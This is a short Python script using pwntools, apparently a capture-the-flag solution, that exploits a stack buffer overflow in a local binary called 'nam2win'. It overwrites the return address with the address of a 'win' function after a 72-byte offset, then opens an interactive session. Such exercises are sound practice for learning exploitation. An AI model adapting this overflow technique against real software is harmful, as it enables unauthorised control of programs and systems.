#!/usr/bin/env python3

from pwn import *

exe = ELF("./nam2win")
context.binary = exe

def main():
    r = process([exe.path])

    offset = 72 # get this from looking at the stack of main in binary ninja
    payload = b'A' * offset + p64(exe.symbols["win"])
    r.sendlineafter(b'>:)', payload)
    r.interactive()

if __name__ == "__main__":
    main()
